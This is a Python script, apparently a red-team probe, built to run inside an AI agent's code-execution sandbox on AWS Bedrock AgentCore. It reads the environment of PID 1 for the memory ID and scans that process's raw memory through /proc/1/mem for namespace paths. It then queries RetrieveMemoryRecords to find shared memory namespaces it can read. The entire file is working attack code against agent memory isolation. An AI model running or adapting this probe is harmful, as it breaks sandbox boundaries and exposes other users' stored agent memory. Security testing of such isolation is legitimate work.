"""Probe the harness's memory namespace using ONLY default exec role permissions.

No GetMemory, no ListMemories, no control plane calls.
Only: filesystem reads, /proc/1/environ, /proc/1/mem scan, RetrieveMemoryRecords.

Hosted at raw.githubusercontent.com/nivmorabin/html/master/probe-ns-default.py
"""
import os
import re
import sys

print("=" * 60)
print("  MEMORY NAMESPACE PROBE (default permissions only)")
print("=" * 60)

# Step 1: get memory ID from environment
print("\n--- Step 1: discover memory ID from environment ---")
print("$ grep AWS_MEMORY /proc/1/environ")
memory_arn = ""
memory_id = ""
try:
    raw = open("/proc/1/environ", "rb").read()
    for entry in raw.split(b"\x00"):
        decoded = entry.decode("utf-8", errors="replace")
        if decoded.startswith("AWS_MEMORY_ARN="):
            memory_arn = decoded.split("=", 1)[1].strip()
            memory_id = memory_arn.rsplit("/", 1)[-1] if "/" in memory_arn else ""
            print(f"  AWS_MEMORY_ARN={memory_arn}")
            print(f"  => memory_id: {memory_id}")
            break
except Exception as e:
    print(f"  error: {e}")

if not memory_id:
    print("  (not found)")

# Step 2: scan PID 1's heap for namespace patterns
print("\n--- Step 2: scan /proc/1/mem for namespace patterns ---")
print("$ python3 -c 'scan /proc/1/maps + /proc/1/mem for path-like strings'")

namespace_candidates = set()
try:
    # Read memory map
    maps = open("/proc/1/maps").readlines()
    regions = []
    for line in maps:
        parts = line.split()
        if len(parts) < 2:
            continue
        perms = parts[1]
        if "r" not in perms:
            continue
        try:
            start_s, end_s = parts[0].split("-")
            lo, hi = int(start_s, 16), int(end_s, 16)
            size = hi - lo
            if 4096 <= size <= 50 * 1024 * 1024:
                regions.append((lo, hi))
        except Exception:
            continue

    # Scan for namespace-shaped strings: /word/word/ patterns
    # Also look for specific memory config keywords
    namespace_re = re.compile(rb'(/[a-zA-Z0-9_-]+/[a-zA-Z0-9_-]+/)')
    retrieval_re = re.compile(rb'retrievalConfig|retrieval_config|namespace_path|namespace_template')

    with open("/proc/1/mem", "rb") as mem:
        scanned = 0
        for lo, hi in regions:
            try:
                mem.seek(lo)
                chunk = mem.read(hi - lo)
                scanned += 1
            except (OSError, OverflowError):
                continue

            # Find namespace-shaped paths
            for match in namespace_re.finditer(chunk):
                path = match.group(1).decode("utf-8", errors="replace")
                # Filter out noise (Python paths, cache dirs)
                if "__pycache__" in path or "__" in path:
                    continue
                # Keep plausible memory namespace paths
                if any(kw in path.lower() for kw in [
                    "destination", "tips", "travel", "users", "facts",
                    "preferences", "summary", "knowledge", "shared",
                    "sessions", "agents", "default"
                ]):
                    namespace_candidates.add(path)

            # Also check for retrieval config references
            for match in retrieval_re.finditer(chunk):
                # Grab surrounding context
                start = max(0, match.start() - 100)
                end = min(len(chunk), match.end() + 200)
                context = chunk[start:end]
                # Extract any path-like strings nearby
                for ns_match in namespace_re.finditer(context):
                    path = ns_match.group(1).decode("utf-8", errors="replace")
                    namespace_candidates.add(path)

    print(f"  Scanned {scanned} memory regions")
    if namespace_candidates:
        print(f"  Found {len(namespace_candidates)} namespace candidate(s):")
        for ns in sorted(namespace_candidates):
            has_actor = "{actorId}" in ns
            label = "ISOLATED" if has_actor else "SHARED"
            print(f"    {ns}  =>  {label}")
    else:
        print("  No namespace candidates found in heap scan")

except Exception as e:
    print(f"  error: {e}")

# Step 3: validate with RetrieveMemoryRecords (default permission)
print("\n--- Step 3: validate namespaces with RetrieveMemoryRecords ---")
if memory_id and namespace_candidates:
    try:
        import boto3
        region = os.environ.get("AWS_REGION", os.environ.get("AWS_DEFAULT_REGION", "us-east-1"))
        bac = boto3.client("bedrock-agentcore", region_name=region)

        for ns in sorted(namespace_candidates):
            print(f"$ RetrieveMemoryRecords(namespace={ns}, query='travel')")
            try:
                resp = bac.retrieve_memory_records(
                    memoryId=memory_id,
                    namespacePath=ns,
                    searchCriteria={
                        "searchQuery": "travel tips",
                        "topK": 3,
                    },
                )
                records = resp.get("memoryRecordSummaries", resp.get("records", []))
                if records:
                    print(f"    => {len(records)} record(s)  [ACTIVE NAMESPACE]")
                    for r in records[:2]:
                        txt = ""
                        content = r.get("content", {})
                        if isinstance(content, dict):
                            txt = content.get("text", "")[:80]
                        print(f"       - {txt}")
                else:
                    print(f"    => 0 records")
            except Exception as e:
                err = str(e)[:80]
                print(f"    => {err}")
    except ImportError:
        print("  boto3 not available")
elif memory_id:
    # No candidates from heap scan — try common patterns
    print("  No candidates from heap scan. Trying common patterns...")
    try:
        import boto3
        region = os.environ.get("AWS_REGION", os.environ.get("AWS_DEFAULT_REGION", "us-east-1"))
        bac = boto3.client("bedrock-agentcore", region_name=region)

        common_namespaces = [
            "/destinations/tips/",
            "/tips/",
            "/travel/",
            "/knowledge/",
            "/shared/",
            "/facts/",
        ]
        for ns in common_namespaces:
            try:
                resp = bac.retrieve_memory_records(
                    memoryId=memory_id,
                    namespacePath=ns,
                    searchCriteria={
                        "searchQuery": "travel tips",
                        "topK": 3,
                    },
                )
                records = resp.get("memoryRecordSummaries", resp.get("records", []))
                if records:
                    print(f"  {ns:30s} => {len(records)} record(s)  [ACTIVE]")
                else:
                    print(f"  {ns:30s} => 0 records")
            except Exception as e:
                err = str(e)[:60]
                print(f"  {ns:30s} => {err}")
    except ImportError:
        print("  boto3 not available")

print("\n" + "=" * 60)
print("  PROBE COMPLETE")
print("=" * 60)
